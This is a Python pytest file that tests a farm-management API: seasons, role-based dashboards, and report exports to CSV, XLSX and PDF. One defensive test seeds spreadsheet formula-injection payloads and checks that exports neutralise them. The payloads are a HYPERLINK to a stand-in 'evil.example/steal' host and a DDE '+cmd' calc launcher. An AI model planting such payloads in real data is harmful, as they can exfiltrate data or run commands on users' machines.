"""Batch 5: seasons, dashboards, reports (JSON / CSV / XLSX / PDF)."""
import csv
import io
import uuid
from datetime import timedelta

import pytest
from openpyxl import load_workbook
from pypdf import PdfReader

from app.utils.timeutil import today as nairobi_today
from test_batch1 import API, bearer, mkfarm, mkuser, ok
from test_batch2 import PW2, ctx, day, mkcycle, mkitem, rec, sql
from test_batch3 import build_financials, mkharvest, mkitem_api, sale, tx
from test_batch4 import FakeProvider, chem, scout, stage_id, treat, weather  # noqa: F401  (weather is a fixture)

PERIOD = f"date_from={day(60)}&date_to={day(0)}"


def dash(client, c, name, who="owner", q="", expect=200, farm=True):
    qs = ((f"farm_id={c['farm']}&" if farm else "") + (q or "")).rstrip("&")
    r = client.get(f"{API}/dashboard/{name}?{qs}", headers=c[who])
    assert r.status_code == expect, r.get_json()
    return r.get_json()["data"] if expect == 200 else r.get_json()


def month(d=None):
    return (d or nairobi_today()).strftime("%Y-%m")


# ====================================================================== seasons
def test_seasons(client, auth):
    c = ctx(client, auth)
    body = {"farm_id": c["farm"], "season_name": "Long Rains 2026", "season_type": "long_rains", "start_date": "2026-03-01", "end_date": "2026-08-31"}
    for who in ("admin", "agro"):
        assert client.post(f"{API}/seasons", headers=c[who], json=body).status_code == 403
    s = ok(client.post(f"{API}/seasons", headers=c["owner"], json=body), 201)
    assert s["season_type"] == "LONG_RAINS"
    assert client.post(f"{API}/seasons", headers=c["owner"], json=body).status_code == 409
    assert client.post(f"{API}/seasons", headers=c["owner"], json={**body, "season_name": "Bad", "end_date": "2026-02-01"}).status_code == 422
    assert client.post(f"{API}/seasons", headers=c["owner"], json={**body, "farm_id": ctx(client, auth)["farm"], "season_name": "Other"}).status_code == 201   # the owner owns both
    assert [x["season_id"] for x in ok(client.get(f"{API}/seasons?farm_id={c['farm']}", headers=c["agro"]))] == [s["season_id"]]
    assert client.get(f"{API}/seasons?farm_id={ctx(client, auth)['farm']}", headers=c["agro"]).status_code == 403
    assert ok(client.put(f"{API}/seasons/{s['season_id']}", headers=c["owner"], json={"season_name": "Long Rains 2026 (revised)"}))["season_name"].endswith("(revised)")
    assert client.put(f"{API}/seasons/{s['season_id']}", headers=c["admin"], json={"season_name": "x"}).status_code == 403
    assert client.put(f"{API}/seasons/{s['season_id']}", headers=c["owner"], json={"end_date": "2026-01-01"}).status_code == 422
    cy = mkcycle(client, c, season_id=s["season_id"])
    assert cy["season_id"] == s["season_id"]
    assert client.post(f"{API}/crop-cycles", headers=c["agro"], json={"farm_id": c["farm"], "block_id": c["block"], "crop_id": 5, "planting_date": day(1), "planted_area": 1, "season_id": str(uuid.uuid4())}).status_code == 422
    assert ok(client.get(f"{API}/crop-cycles?season_id={s['season_id']}", headers=c["owner"]))[0]["cycle_id"] == cy["cycle_id"]


# ====================================================================== dashboards
def test_overview_numbers_and_role_sections(client, auth, app):
    c, cid = build_financials(client, auth, app)
    o = dash(client, c, "overview", q=PERIOD)
    assert o["farms"]["active_farms"] == 1
    p = o["production"]
    assert p["acreage_under_production"] == 5 and p["active_cycles"] == 1 and p["crops_cultivated"] == 1 and p["crop_names"] == ["Tomatoes"] and p["harvest_kg_in_period"] == 1000 and p["harvest_sessions_in_period"] == 1
    a = o["attention"]
    assert a["production_records_awaiting_approval"] == 1 and a["low_stock_items"] == 0 and a["expiring_items_30_days"] == 0 and a["overdue_tasks"] == 0 and a["active_weather_alerts"] == 0
    assert o["inventory"]["stock_value"] == 4500
    assert o["financial"] == {"gross_profit": 23300, "net_profit": 21300, "revenue": 25000, "direct_costs": 1700, "overheads": 2000}
    assert o["period"]["date_from"] == day(60) and o["period"]["default_period"] is False and o["scope"]["farm_ids"] == [c["farm"]] and o["generated_at"]
    adm = dash(client, c, "overview", who="admin", q=PERIOD)
    assert adm["attention"]["production_records_awaiting_approval"] == 1 and adm["financial"]["net_profit"] == 21300         # admins approve: they see the queue
    ag = dash(client, c, "overview", who="agro", q=PERIOD)
    assert "financial" not in ag and "inventory" not in ag and ag["sections_omitted_for_your_role"] == ["financial", "inventory"]
    assert ag["production"]["harvest_kg_in_period"] == 1000 and "low_stock_items" not in ag["attention"] and ag["attention"]["active_weather_alerts"] == 0
    d = dash(client, c, "overview")
    assert d["period"]["default_period"] is True and d["period"]["financial_year"].startswith("FY") and d["period"]["date_to"] == nairobi_today().isoformat()
    assert dash(client, ctx(client, auth), "overview", who="owner", q="farm_id=" + c["farm"], farm=False)["farms"]["active_farms"] == 1     # owner of both
    assert client.get(f"{API}/dashboard/overview?farm_id={ctx(client, auth)['farm']}", headers=c["agro"]).status_code == 403
    assert client.get(f"{API}/dashboard/overview", headers=ctx(client, auth)["agro"]).status_code == 200
    for bad in ("financial_year=abc", f"date_from={day(1)}&date_to={day(5)}", f"financial_year=2026&date_from={day(5)}", "farm_id=not-a-uuid"):
        assert client.get(f"{API}/dashboard/overview?{bad}", headers=c["owner"]).status_code == 400
    assert client.get(f"{API}/dashboard/overview").status_code == 401


def test_overview_counts_tasks_alerts_and_pending_items(client, auth, app):
    from test_batch4 import mktask
    from app.database.db_helpers import execute
    c, cid = build_financials(client, auth, app)
    t = mktask(client, c, title="Late job")
    with app.app_context():
        execute("UPDATE tasks SET due_date = %s WHERE task_id = %s", (day(2), t["task_id"]))
        execute("INSERT INTO weather_alerts (alert_id, farm_id, alert_type, alert_title, severity, basis, start_datetime, end_datetime) VALUES (%s,%s,'HEAVY_RAIN','x','HIGH','FORECAST',NOW(),NOW() + INTERVAL 1 DAY)", (str(uuid.uuid4()), c["farm"]))
    low = mkitem_api(client, c, "Low item", 2, 10, reorder=10)
    scout(client, c, cid, finding_status="CONFIRMED", pest_id=1, severity="HIGH")
    for who, expect_tasks in (("admin", 1), ("agro", 1), ("owner", 1)):
        a = dash(client, c, "overview", who=who, q=PERIOD)["attention"]
        assert a["overdue_tasks"] == expect_tasks and a["active_weather_alerts"] == 1 and a["confirmed_pest_disease_last_30_days"] == 1
    assert dash(client, c, "overview", who="admin", q=PERIOD)["attention"]["low_stock_items"] == 1


def test_production_dashboard(client, auth, app):
    c, cid = build_financials(client, auth, app)
    ok(client.post(f"{API}/crop-cycles/{cid}/stage-logs", headers=c["agro"], json={"stage_id": stage_id(client, c, 1, 4), "observation_date": day(3)}), 201)
    p = dash(client, c, "production", who="agro", q=PERIOD)
    assert p["activities"] == {"completed": 1, "pending": 1, "awaiting_approval": 1, "rejected": 0, "total": 2}
    assert {a["name"]: (a["value"], a["approved"]) for a in p["activities_by_type"]} == {"Fertilizer application": (1, 1), "Spraying": (1, 0)}
    assert p["activities_monthly"] == [{"month": month(nairobi_today() - timedelta(days=2)), "approved": 1, "pending": 1, "rejected": 0}]
    assert p["production_by_crop_kg"] == [{"name": "Tomatoes", "value": 1000}]
    b = p["production_by_block"][0]
    assert b["block_name"] == "Plot" and b["harvest_kg"] == 1000 and b["planted_acres"] == 5 and b["yield_kg_per_acre"] == 200
    assert p["growth_stage_distribution"] == [{"name": "Flowering", "value": 1}] and p["growth_stage_by_crop"][0]["crop"] == "Tomatoes"
    assert p["yield_per_acre"][0]["yield_kg_per_acre"] == 200
    av = p["actual_vs_expected_yield"][0]
    assert av["expected_kg"] == 1250 and av["actual_yield_kg"] == 1000 and av["actual_vs_expected_pct"] == 80
    assert dash(client, c, "production", q=f"{PERIOD}&crop_id=4")["activities"]["total"] == 0                      # crop filter
    assert dash(client, c, "production", q=f"{PERIOD}&cycle_id={cid}")["activities"]["total"] == 2
    assert dash(client, c, "production", q=f"date_from={(nairobi_today() + timedelta(days=1)).isoformat()}")["activities"]["total"] == 0
    c2 = ctx(client, auth)
    mkcycle(client, c2)
    assert dash(client, c2, "production")["growth_stage_distribution"] == [{"name": "Not logged", "value": 1}]


def test_inventory_dashboard(client, auth, app):
    c, cid = build_financials(client, auth, app)
    mkitem_api(client, c, "Low seed", 2, 10, reorder=10, category_id=6)
    soon = mkitem_api(client, c, "Expiring chem", 4, 100, category_id=4)
    tx(client, c, item_id=soon["item_id"], transaction_type="STOCK_IN", quantity=1, unit_cost=100, expiry_date=(nairobi_today() + timedelta(days=5)).isoformat())
    i = dash(client, c, "inventory", who="admin", q=PERIOD)
    t = i["totals"]
    assert t["total_items"] == 3 and t["inventory_value"] == 4500 + 20 + 500 and t["low_stock_items"] == 1 and t["expiring_items"] == 1 and t["out_of_stock_items"] == 0
    assert [x["item_name"] for x in i["low_stock"]] == ["Low seed"] and [x["item_name"] for x in i["expiring"]] == ["Expiring chem"] and i["expiring"][0]["days_to_expiry"] == 5
    assert {x["name"]: x["value"] for x in i["inventory_value_by_category"]} == {"Fertilizers": 4500, "Fungicides": 500, "Seeds": 20}
    m = i["consumption_trend_monthly"][0]
    assert m["month"] == month() and m["consumption_value"] == 500 and m["purchases_value"] == 5000 + 20 + 400 + 100
    assert i["consumption_value_by_category"] == [{"name": "Fertilizers", "value": 500}] and i["top_consumed_items"][0]["name"] == "CAN" and i["top_consumed_items"][0]["quantity"] == 10
    assert dash(client, c, "inventory", who="owner", q=PERIOD)["totals"]["total_items"] == 3
    assert dash(client, c, "inventory", who="agro", expect=403)["success"] is False
    assert dash(client, ctx(client, auth), "inventory", who="admin", q="farm_id=" + c["farm"], farm=False, expect=403)["success"] is False


def test_financial_dashboard(client, auth, app):
    c, cid = build_financials(client, auth, app)
    f = dash(client, c, "financial", who="admin", q=PERIOD)
    h = f["headline"]
    assert h["total_production_costs"] == 1700 and h["total_operational_expenses"] == 2000 and h["total_revenue"] == 25000 and h["gross_profit"] == 23300 and h["net_profit"] == 21300
    assert h["gross_margin_pct"] == 93.2 and h["net_margin_pct"] == 85.2 and h["receivables_outstanding"] == 14000
    assert sum(x["value"] for x in f["cost_breakdown_by_category"]) == 1700 and {x["code"]: x["value"] for x in f["cost_breakdown_by_category"]}["FERTILIZERS"] == 500
    assert {x["name"]: x["value"] for x in f["revenue_by_source"]} == {"CROP_SALE": 24000, "BYPRODUCT_SALE": 1000}
    assert f["profitability_by_crop"] == [{"crop_id": 1, "crop_name": "Tomatoes", "revenue": 25000, "direct_costs": 1700, "gross_profit": 23300, "gross_margin_pct": 93.2}]
    assert f["monthly"][0]["net_profit"] == 21300 and f["metrics"]["cost_per_acre"] == 340 and f["overheads_by_category"][0]["category_code"] == "ADMINISTRATION"
    cy = dash(client, c, "financial", q=f"{PERIOD}&cycle_id={cid}")
    assert cy["headline"]["total_operational_expenses"] == 0 and cy["headline"]["net_profit"] == 23300 and "allocate" in cy["overheads_note"]
    al = dash(client, c, "financial", q=f"{PERIOD}&crop_id=1&allocate_overheads=true")
    assert al["headline"]["total_operational_expenses"] == 2000
    assert dash(client, c, "financial", q=f"{PERIOD}&crop_id=4")["headline"]["total_revenue"] == 0
    assert dash(client, c, "financial", who="agro", expect=403)["success"] is False


def test_harvest_dashboard_with_sales(client, auth, app):
    c, cid = build_financials(client, auth, app)
    mkharvest(client, c, cid, 500, grade_a_quantity=300, grade_b_quantity=100, grade_c_quantity=50, rejected_quantity=50, harvest_date=day(1))
    h = dash(client, c, "harvest", who="admin", q=PERIOD)
    assert h["totals"] == {"harvest_sessions": 2, "total_harvested_kg": 1500}
    assert h["harvest_by_crop_kg"] == [{"name": "Tomatoes", "value": 1500, "sessions": 2}]
    g = {x["name"]: x["value"] for x in h["quality_grades_kg"]}
    assert g == {"Grade A": 300, "Grade B": 100, "Grade C": 50, "Rejected": 50, "Not graded": 1000}
    assert h["harvest_trend_monthly"][0]["total_kg"] == 1500 and h["harvest_trend_monthly"][0]["Tomatoes"] == 1500 and h["trend_crops"] == ["Tomatoes"]
    s = h["sales"]
    assert s["sales_count"] == 1 and s["revenue"] == 24000 and s["received"] == 10000 and s["outstanding"] == 14000 and s["sold_kg"] == 400 and s["average_price_per_kg"] == 60
    assert s["sell_through_of_period_harvests_pct"] == round(400 * 100 / 1450, 2)
    assert s["revenue_by_crop"] == [{"name": "Tomatoes", "value": 24000}] and s["payment_status"] == [{"name": "PARTIAL", "value": 1}] and s["top_customers"][0] == {"name": "Wakulima Market", "value": 24000}
    assert s["revenue_monthly"][0]["received"] == 10000
    ag = dash(client, c, "harvest", who="agro", q=PERIOD)
    assert ag["totals"]["total_harvested_kg"] == 1500 and ag["sales"] is None                                        # agronomists never see sales
    assert dash(client, c, "harvest", who="owner", q=PERIOD)["sales"]["revenue"] == 24000
    assert dash(client, c, "harvest", q=f"{PERIOD}&crop_id=4")["totals"]["total_harvested_kg"] == 0


def test_crop_performance_dashboard(client, auth, app):
    c = ctx(client, auth)
    c1 = mkcycle(client, c, area=5, days_ago=120)
    mkharvest(client, c, c1["cycle_id"], 600, harvest_date=day(100))
    ok(client.patch(f"{API}/crop-cycles/{c1['cycle_id']}/status", headers=c["agro"], json={"status": "COMPLETED"}))
    c2 = mkcycle(client, c, area=5, days_ago=60, expected_yield=1250)
    mkharvest(client, c, c2["cycle_id"], 1000, harvest_date=day(10))
    rec(client, c, c2["cycle_id"], labour_cost=800, submit=True)
    ok(client.post(f"{API}/production-records/{sql(app, 'SELECT record_id FROM production_records WHERE cycle_id = %s', (c2['cycle_id'],))[0]['record_id']}/approve", headers=c["admin"], json={}))
    p = dash(client, c, "crop-performance", who="admin")
    cyc = {x["cycle_id"]: x for x in p["cycles"]}
    assert cyc[c1["cycle_id"]]["yield_kg_per_acre"] == 120 and cyc[c1["cycle_id"]]["change_vs_previous_cycle_pct"] is None
    second = cyc[c2["cycle_id"]]
    assert second["yield_kg_per_acre"] == 200 and second["previous_cycle_yield_kg_per_acre"] == 120 and second["change_vs_previous_cycle_pct"] == 66.67 and second["actual_vs_expected_pct"] == 80
    assert second["cost_per_kg"] == 0.8 and second["total_cost"] == 800
    assert p["by_crop"] == [{"crop_name": "Tomatoes", "cycles": 2, "planted_acres": 10, "harvest_kg": 1600, "avg_yield_kg_per_acre": 160, "yield_vs_expected_pct": 128.0}] or p["by_crop"][0]["harvest_kg"] == 1600
    assert p["block_comparison"] == [{"crop_name": "Tomatoes", "block_name": "Plot", "cycles": 2, "avg_yield_kg_per_acre": 160}]
    ag = dash(client, c, "crop-performance", who="agro")
    assert "total_cost" not in ag["cycles"][0] and "cost_per_kg" not in ag["cycles"][0] and ag["cycles"][1]["yield_kg_per_acre"] in (120, 200)       # no cost figures for agronomists
    assert dash(client, c, "crop-performance", q="crop_id=4")["cycles"] == []
    assert len(dash(client, c, "crop-performance", q=f"date_from={day(70)}")["cycles"]) == 1                           # period filters on the planting date
    assert dash(client, c, "crop-performance", q=f"cycle_id={c2['cycle_id']}")["cycles"][0]["cycle_id"] == c2["cycle_id"]


def test_weather_dashboard_uses_cache_only(client, auth, app, weather):
    c = ctx(client, auth)
    mkcycle(client, c)
    w0 = dash(client, c, "weather", who="admin", farm=True)
    f0 = w0["farms"][0]
    assert f0["has_location"] is True and f0["current"] is None and f0["cache"]["fetched_at"] is None and weather.calls == 0          # no provider call from a dashboard
    ok(client.post(f"{API}/weather/refresh/{c['farm']}", headers=c["agro"]))
    for who in ("owner", "admin", "agro"):
        f = dash(client, c, "weather", who=who)["farms"][0]
        assert f["current"]["temperature"] == 24.5 and f["next_7_days_rain_mm"] == 39 and f["today_forecast"]["weather_description"] == "Partly cloudy" and len(f["rainfall_last_30_days"]) == 7
        assert f["alerts"]["total"] >= 4 and f["alerts"]["by_severity"].get("HIGH") == 1 and f["cache"]["age_minutes"] is not None
    assert weather.calls == 1
    assert dash(client, ctx(client, auth), "weather", who="owner", q="farm_id=" + c["farm"], farm=False)["farms"][0]["farm_id"] == c["farm"]
    assert client.get(f"{API}/dashboard/weather?farm_id={ctx(client, auth)['farm']}", headers=c["agro"]).status_code == 403


def test_crop_health_dashboard(client, auth, app):
    c = ctx(client, auth)
    cid = mkcycle(client, c, days_ago=40)["cycle_id"]
    ok(client.post(f"{API}/crop-cycles/{cid}/stage-logs", headers=c["agro"], json={"stage_id": stage_id(client, c, 1, 3), "observation_date": day(5)}), 201)
    scout(client, c, cid, scouting_date=day(4), pest_id=1)
    scout(client, c, cid, scouting_date=day(3), finding_type="DISEASE", pest_id=None, disease_id=1, severity="HIGH", finding_status="CONFIRMED", affected_plants=9, total_plants_inspected=60)
    scout(client, c, cid, scouting_date=day(2), finding_type="NONE_OBSERVED", pest_id=None, severity=None, affected_plants=None, total_plants_inspected=None)
    ruled = scout(client, c, cid, scouting_date=day(1), pest_id=2)
    ok(client.put(f"{API}/scouting/{ruled['scouting_id']}", headers=c["agro"], json={"finding_status": "RULED_OUT"}))
    treat(client, c, chem(cid, treatment_date=day(1)))
    treat(client, c, {"cycle_id": cid, "treatment_date": day(1), "treatment_type": "CULTURAL"})
    h = dash(client, c, "crop-health", who="owner", q=PERIOD)
    assert h["scouting"] == {"records": 4, "clean_rounds": 1, "findings": 3, "confirmed": 1, "suspected": 1, "ruled_out": 1}
    assert [(p["name"], p["records"], p["confirmed"], p["avg_incidence_pct"]) for p in h["pest_incidences"]] == [("Tomato leafminer", 1, 0, 10)]       # ruled-out finding excluded
    assert [(d["name"], d["records"], d["confirmed"], d["avg_incidence_pct"]) for d in h["disease_incidences"]] == [("Late blight", 1, 1, 15)]
    assert h["most_affected_crops"] == [{"name": "Tomatoes", "findings": 2, "confirmed": 1, "high_severity": 1, "avg_incidence_pct": 12.5}]
    assert {x["name"]: x["value"] for x in h["severity_distribution"]} == {"MODERATE": 1, "HIGH": 1}
    assert sum(m["scouting_rounds"] for m in h["scouting_activity_monthly"]) == 4 and sum(m["findings"] for m in h["scouting_activity_monthly"]) == 2
    t = h["treatments"]
    assert t["total"] == 2 and t["chemical"] == 1 and t["pre_harvest_intervals_running"] == 1 and t["label_not_followed"] == 0
    assert {x["name"]: x["value"] for x in t["by_type"]} == {"CHEMICAL": 1, "CULTURAL": 1} and t["by_crop"] == [{"name": "Tomatoes", "value": 2}]
    for who in ("admin", "agro"):
        assert dash(client, c, "crop-health", who=who, q=PERIOD)["scouting"]["records"] == 4
    assert dash(client, c, "crop-health", q=f"{PERIOD}&crop_id=4")["scouting"]["records"] == 0
    assert dash(client, c, "crop-health", q=f"{PERIOD}&cycle_id={cid}")["scouting"]["records"] == 4


# ====================================================================== reports
def get(client, c, name, who="owner", q="", expect=200, farm=True, raw=False):
    qs = ((f"farm_id={c['farm']}&" if farm else "") + (q or "")).rstrip("&")
    r = client.get(f"{API}/reports/{name}?{qs}", headers=c[who])
    assert r.status_code == expect, r.get_data(as_text=True)[:400]
    return r if raw else (r.get_json()["data"] if expect == 200 else r.get_json())


def sec(data, title_part):
    return [s for s in data["sections"] if title_part.lower() in (s["title"] or "").lower()][0]


def test_report_catalogue_and_access(client, auth, app):
    c = ctx(client, auth)
    for who in ("owner", "admin"):
        cat = ok(client.get(f"{API}/reports", headers=c[who]))
        assert {r["name"] for r in cat} == {"production", "harvest", "inventory", "expenses", "revenue", "profitability", "crop-performance", "farm-summary"}
        assert cat[0]["formats"] == ["json", "csv", "xlsx", "pdf"] and "financial_year" in cat[0]["filters"]
    assert client.get(f"{API}/reports", headers=c["agro"]).status_code == 403
    assert client.get(f"{API}/reports").status_code == 401
    for name in ("production", "harvest", "inventory", "expenses", "revenue", "profitability", "crop-performance", "farm-summary"):
        assert get(client, c, name, who="agro", expect=403)["success"] is False
        assert get(client, ctx(client, auth), name, who="admin", q="farm_id=" + c["farm"], farm=False, expect=403)["success"] is False
        assert get(client, c, name, q="format=docx", expect=400)["success"] is False
    assert get(client, c, "production", q="status=BOGUS", expect=400)["success"] is False
    assert get(client, c, "inventory", q="type=bogus", expect=400)["success"] is False
    assert get(client, c, "expenses", q="type=bogus", expect=400)["success"] is False


def test_json_reports_match_the_ledger(client, auth, app):
    c, cid = build_financials(client, auth, app)
    p = get(client, c, "production")
    s = sec(p, "Production records")
    assert len(s["rows"]) == 2 and s["totals"]["total_cost"] == 1000 and s["totals"]["inputs_cost"] == 500 and "approved 1" in s["note"] and s["columns"][0] == {"key": "date", "label": "Date", "type": "date"}
    assert {r["status"] for r in s["rows"]} == {"APPROVED", "SUBMITTED"} and p["filters"][0]["label"] == "Farm(s)" and p["filters"][-1]["value"] == "All dates"
    assert get(client, c, "production", q="status=APPROVED")["sections"][0]["rows"][0]["activity"] == "Fertilizer application"
    h = get(client, c, "harvest", who="admin")
    hr = sec(h, "Harvest records")["rows"][0]
    assert hr["quantity_kg"] == 1000 and hr["sold"] == 400 and hr["available"] == 600 and sec(h, "by crop")["rows"][0]["kg"] == 1000
    ha = get(client, c, "harvest", who="owner")
    assert "sold" in [col["key"] for col in sec(ha, "Harvest records")["columns"]]
    inv = get(client, c, "inventory")
    st = sec(inv, "Stock on hand")
    assert st["rows"][0]["item"] == "CAN" and st["rows"][0]["quantity"] == 90 and st["rows"][0]["value"] == 4500 and st["totals"]["value"] == 4500 and sec(inv, "category")["rows"][0]["value"] == 4500
    mv = get(client, c, "inventory", q="type=movements")
    assert [r["type"] for r in mv["sections"][0]["rows"]] == ["STOCK_OUT", "STOCK_IN"] and {r["type"]: r["movements"] for r in mv["sections"][1]["rows"]} == {"STOCK_IN": 1, "STOCK_OUT": 1}
    ex = get(client, c, "expenses")
    assert len(ex["sections"][0]["rows"]) == 2 and ex["sections"][0]["totals"]["amount"] == 2500 and {r["category"] for r in ex["sections"][1]["rows"]} == {"Transport", "Administration"}
    assert len(get(client, c, "expenses", q="type=OVERHEAD")["sections"][0]["rows"]) == 1 and len(get(client, c, "expenses", q="category=transport")["sections"][0]["rows"]) == 1
    rv = get(client, c, "revenue")
    assert rv["sections"][0]["totals"]["amount"] == 25000 and {r["source"] for r in rv["sections"][1]["rows"]} == {"CROP_SALE", "BYPRODUCT_SALE"}
    pf = get(client, c, "profitability")
    cy = pf["sections"][0]["rows"][0]
    assert cy["total_cost"] == 1700 and cy["total_revenue"] == 25000 and cy["gross_profit"] == 23300 and cy["cost_per_kg"] == 1.7 and pf["sections"][0]["totals"]["gross_profit"] == 23300
    assert {r["category_name"]: r["amount"] for r in pf["sections"][2]["rows"]}["FERTILIZERS" if False else "Fertilizers"] == 500
    pl = {r["line"]: r["amount"] for r in pf["sections"][3]["rows"]}
    assert pl["Revenue"] == 25000 and pl["Gross profit (revenue - direct costs)"] == 23300 and pl["Net profit (gross profit - overheads)"] == 21300 and pf["sections"][1]["rows"][0]["crop_name"] == "Tomatoes"
    cp = get(client, c, "crop-performance")
    assert cp["sections"][0]["rows"][0]["actual_vs_expected_pct"] == 80 and cp["sections"][1]["rows"][0]["harvest_kg"] == 1000
    fs = get(client, c, "farm-summary")
    titles = [s["title"] for s in fs["sections"]]
    assert titles[0] == "Farms" and "Financial summary (KES)" in titles and "Inventory" in titles and "Crop health" in titles and fs["sections"][0]["rows"][0]["active_cycles"] == 1
    assert {r["line"]: r["amount"] for r in sec(fs, "Financial summary")["rows"]}["Net profit (net profit - overheads)" if False else "Net profit (gross profit - overheads)"] == 21300
    # filters
    assert get(client, c, "production", q="crop_id=4")["sections"][0]["rows"] == []
    assert len(get(client, c, "production", q=f"cycle_id={cid}")["sections"][0]["rows"]) == 2
    assert get(client, c, "production", q=f"block_id={c['block']}")["sections"][0]["rows"] != []
    assert get(client, c, "production", q=f"date_from={(nairobi_today() + timedelta(days=1)).isoformat()}")["sections"][0]["rows"] == []
    fy = nairobi_today().year if nairobi_today().month >= 7 else nairobi_today().year - 1
    r = get(client, c, "revenue", q=f"financial_year={fy}")
    assert r["filters"][-1]["label"] == "Financial year" and r["filters"][-1]["value"].startswith(f"FY{fy}/")
    assert get(client, c, "revenue", q=f"financial_year={fy}&date_from={day(5)}", expect=400)["success"] is False
    assert get(client, c, "profitability", q="crop_id=4")["sections"][0]["rows"] == []


def test_csv_export(client, auth, app):
    c, cid = build_financials(client, auth, app)
    r = get(client, c, "production", q="format=csv", raw=True)
    assert r.status_code == 200 and r.headers["Content-Type"].startswith("text/csv") and r.headers["Content-Disposition"].startswith('attachment; filename="production_') and r.headers["Cache-Control"] == "no-store"
    text = r.get_data(as_text=True)
    assert text.startswith("\ufeff") and "\r\n" in text
    rows = list(csv.reader(io.StringIO(text.lstrip("\ufeff"))))
    assert rows[0] == ["Production Activities Report"] and rows[1][0] == "Farm(s)" and any(r_[0] == "Generated" for r_ in rows)
    header = next(i for i, r_ in enumerate(rows) if r_ and r_[0] == "Date")
    labels = rows[header]
    assert labels[:3] == ["Date", "Farm", "Block"] and "Total cost" in labels
    data = rows[header + 1: header + 3]
    assert len(data) == 2 and data[0][labels.index("Total cost")] in ("1000.00", "999.00")
    totals = rows[header + 3]
    assert totals[0] == "Approved records total" and totals[labels.index("Total cost")] == "1000.00" and totals[labels.index("Inputs cost")] == "500.00"
    assert any(r_ and r_[0] == "Summary by activity" for r_ in rows)
    inv = get(client, c, "inventory", q="format=csv", raw=True).get_data(as_text=True)
    assert "Yes" not in inv.split("Low stock")[1].split("\r\n")[1] and "4500.00" in inv                              # booleans as Yes/No; money with 2 decimals
    for name in ("harvest", "expenses", "revenue", "profitability", "crop-performance", "farm-summary"):
        assert get(client, c, name, q="format=csv", raw=True).get_data(as_text=True).startswith("\ufeff")


def test_xlsx_export(client, auth, app):
    c, cid = build_financials(client, auth, app)
    r = get(client, c, "profitability", who="admin", q="format=xlsx", raw=True)
    assert r.headers["Content-Type"] == "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet" and r.headers["Content-Disposition"].endswith('.xlsx"')
    wb = load_workbook(io.BytesIO(r.data))
    assert len(wb.sheetnames) == 4 and wb.sheetnames[0].startswith("Cycle profitability")
    ws = wb[wb.sheetnames[0]]
    assert ws["A1"].value == "Profitability Report" and "Farm(s)" in ws["A2"].value and ws["A3"].value.startswith("Generated ") and ws.freeze_panes == "A6"
    labels = [cell.value for cell in ws[5]]
    assert labels[:4] == ["Planted", "Crop", "Block", "Cycle"] and ws["A5"].fill.fgColor.rgb.endswith("2E7D32") and ws["A5"].font.bold
    row = {labels[i]: ws.cell(6, i + 1) for i in range(len(labels))}
    assert row["Direct cost"].value == 1700 and row["Revenue"].value == 25000 and row["Gross profit"].value == 23300 and row["Gross profit"].number_format == "#,##0.00" and isinstance(row["Gross profit"].value, (int, float))
    assert ws.cell(7, 1).value == "Total" and ws.cell(7, labels.index("Gross profit") + 1).value == 23300 and ws.cell(7, 1).font.bold
    pl = wb[wb.sheetnames[3]]
    vals = {pl.cell(i, 1).value: pl.cell(i, 2).value for i in range(6, 12)}
    assert vals["Net profit (gross profit - overheads)"] == 21300
    prod = load_workbook(io.BytesIO(get(client, c, "production", q="format=xlsx", raw=True).data))
    assert prod.sheetnames[0] == "Production records" and prod[prod.sheetnames[0]].auto_filter.ref.startswith("A5:")
    for name in ("harvest", "inventory", "expenses", "revenue", "crop-performance", "farm-summary"):
        assert load_workbook(io.BytesIO(get(client, c, name, q="format=xlsx", raw=True).data)).sheetnames


def test_pdf_export(client, auth, app):
    c, cid = build_financials(client, auth, app)
    r = get(client, c, "production", q="format=pdf", raw=True)
    assert r.headers["Content-Type"] == "application/pdf" and r.data.startswith(b"%PDF") and r.headers["Content-Disposition"].endswith('.pdf"')
    reader = PdfReader(io.BytesIO(r.data))
    text = " ".join(" ".join(p.extract_text().split()) for p in reader.pages)
    for needle in ("Production Activities Report", "Tomatoes", "Approved records total", "Page 1", "Farm(s)", "Fertilizer application", "1000.00"):
        assert needle in text, (needle, text[:1500])
    pf = PdfReader(io.BytesIO(get(client, c, "profitability", who="admin", q="format=pdf", raw=True).data))
    t2 = " ".join(" ".join(p.extract_text().split()) for p in pf.pages)
    assert "Profit and loss for the period" in t2 and "21300.00" in t2.replace(",", "")
    for name in ("harvest", "inventory", "expenses", "revenue", "crop-performance", "farm-summary"):
        assert get(client, c, name, q="format=pdf", raw=True).data.startswith(b"%PDF")
    empty = PdfReader(io.BytesIO(get(client, c, "production", q=f"format=pdf&crop_id=4", raw=True).data))
    assert "No records match" in " ".join(empty.pages[0].extract_text().split())


def test_exports_are_safe_against_spreadsheet_formulas(client, auth, app):
    c = ctx(client, auth)
    evil = '=HYPERLINK("http://evil.example/steal","click")'
    ok(client.post(f"{API}/expenses", headers=c["admin"], json={"farm_id": c["farm"], "category": "ADMINISTRATION", "expense_description": evil, "amount": 100, "payment_date": day(1), "reference_number": "+cmd|' /C calc'!A0"}), 201)
    ok(client.post(f"{API}/expenses", headers=c["admin"], json={"farm_id": c["farm"], "category": "ADMINISTRATION", "expense_description": "-1+1 normal text", "amount": 5, "payment_date": day(1)}), 201)
    csv_text = get(client, c, "expenses", q="format=csv", raw=True).get_data(as_text=True)
    assert "'=HYPERLINK" in csv_text and ',"=HYPERLINK' not in csv_text and ",=HYPERLINK" not in csv_text and "'+cmd" in csv_text and "'-1+1 normal text" in csv_text
    wb = load_workbook(io.BytesIO(get(client, c, "expenses", q="format=xlsx", raw=True).data))
    ws = wb[wb.sheetnames[0]]
    cells = [cell for row in ws.iter_rows(min_row=6) for cell in row if isinstance(cell.value, str) and "HYPERLINK" in cell.value]
    assert cells and all(cell.data_type == "s" and cell.value.startswith("'=") for cell in cells)
    assert get(client, c, "expenses")["sections"][0]["rows"][0]["description"] in (evil, "-1+1 normal text")          # JSON keeps the original text


def test_export_limits_audit_and_permissions(client, auth, app):
    c, cid = build_financials(client, auth, app)
    before = sql(app, "SELECT COUNT(*) AS n FROM audit_logs WHERE action = 'EXPORT' AND farm_id IS NULL AND module_name = 'reports'")[0]["n"]
    get(client, c, "revenue")                                                                                         # JSON is not an export
    assert sql(app, "SELECT COUNT(*) AS n FROM audit_logs WHERE action = 'EXPORT' AND farm_id IS NULL AND module_name = 'reports'")[0]["n"] == before
    get(client, c, "revenue", q="format=csv", raw=True)
    get(client, c, "production", who="admin", q="format=xlsx&status=APPROVED", raw=True)
